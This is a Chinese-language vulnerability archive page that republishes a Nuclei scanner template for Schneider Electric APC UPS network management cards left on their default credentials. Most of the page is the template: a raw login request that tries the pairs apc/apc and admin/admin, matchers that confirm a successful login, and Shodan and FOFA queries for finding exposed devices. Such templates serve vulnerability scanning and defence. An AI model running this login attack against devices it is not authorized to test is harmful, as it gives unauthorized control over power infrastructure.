---
title: 'apc-nmc-default-login: Schneider Electric APC NMC - Default Login'
cve: ''
severity: 高危
type: ''
vendor: schneider-electric
product: Schneider Electric APC NMC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apc-nmc/apc-nmc-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Z0V4spycngAvjA99i1bFfzv1ZfnOxQaduzHxarui1XQR2sbS5pSasEBwPIUHfmq9-mYXvyumJoh6C5gXDXNS1qvTprFE-dmqkpHerw7RjjnHxT8
references:
- https://www.se.com/us/en/faqs/FA156075/
- https://iportal.se.com/Contents/docs/UPS-PMAR-9LLJMN_R0_EN.PDF
- https://www.reddit.com/r/homelab/comments/1g773g0/apc_ups_usernamepassword/
- https://community.se.com/t5/APC-UPS-Data-Center-Enterprise/APC-10KA-After-resetting-NMC-Card-default-username-and-password/td-p/476370
- https://www.youtube.com/watch?v=PSzkHWVQfAo
- http://cdn.cnetcontent.com/5a/ff/5aff489b-af9f-4929-b73f-1045d39fc32e.pdf
- https://community.se.com/t5/APC-UPS-Data-Center-Enterprise/AP9617-NMC-Password-issue/td-p/333931
- https://iportal.se.com/Contents/docs/UPS-PMAR-8P9G2C_R2_EN.PDF
- https://www.se.com/us/en/faqs/FAQ000256000/
- https://www.se.com/us/en/faqs/FA156064/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.3
---

# apc-nmc-default-login: Schneider Electric APC NMC - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z0V4spycngAvjA99i1bFfzv1ZfnOxQaduzHxarui1XQR2sbS5pSasEBwPIUHfmq9-mYXvyumJoh6C5gXDXNS1qvTprFE-dmqkpHerw7RjjnHxT8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Schneider Electric APC NMC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Schneider Electric APC Network Management Cards with default credentials.

## PoC

```yaml
id: apc-nmc-default-login

info:
  name: Schneider Electric APC NMC - Default Login
  author: x-stp
  severity: high
  description: |
    Schneider Electric APC Network Management Cards with default credentials.
  reference:
    - https://www.apc.com/us/en/faqs/FA156047/
  classification:
    cwe-id: CWE-522
    cvss-score: 8.6
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:L
    cpe: cpe:2.3:o:schneider-electric:network_management_card_firmware:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 4
    shodan-query: title:"APC | Log On"
    fofa-query: title="APC | Log On"
    product: apc-network-management-card
    vendor: schneider-electric
  tags: apc,default-login,iot,ups,vuln

http:
  - raw:
      - |
        POST /Forms/login1 HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        login_username={{username}}&login_password={{password}}&prefLanguage=00000000&submit=Log+On

    attack: pitchfork
    payloads:
      username:
        - apc
        - admin
      password:
        - apc
        - admin

    matchers-condition: and
    matchers:
      - type: regex
        part: header
        regex:
          - "(?i)Location: .*/NMC/"

      - type: regex
        part: header
        regex:
          - "(?i)Set-Cookie: APC[^=]+=[^;]+"

      - type: status
        status:
          - 303
# digest: 4a0a0047304502210085aaf1ae1957fdae33cdc93620586078139eb1c7c211da70a3ea7054787c517702201bf6dc15b67a36399b346ce69298334e05becce166e2fd6d4591f52a99aa48f6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apc-nmc-default-login-schneider-electric-apc-nmc-default-login.yaml`](../../pocs/2025/2025_apc-nmc-default-login-schneider-electric-apc-nmc-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apc-nmc/apc-nmc-default-login.yaml
- https://www.se.com/us/en/faqs/FA156075/
- https://iportal.se.com/Contents/docs/UPS-PMAR-9LLJMN_R0_EN.PDF
- https://www.reddit.com/r/homelab/comments/1g773g0/apc_ups_usernamepassword/
- https://community.se.com/t5/APC-UPS-Data-Center-Enterprise/APC-10KA-After-resetting-NMC-Card-default-username-and-password/td-p/476370
- https://www.youtube.com/watch?v=PSzkHWVQfAo
- http://cdn.cnetcontent.com/5a/ff/5aff489b-af9f-4929-b73f-1045d39fc32e.pdf
- https://community.se.com/t5/APC-UPS-Data-Center-Enterprise/AP9617-NMC-Password-issue/td-p/333931
- https://iportal.se.com/Contents/docs/UPS-PMAR-8P9G2C_R2_EN.PDF
- https://www.se.com/us/en/faqs/FAQ000256000/
- https://www.se.com/us/en/faqs/FA156064/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.3
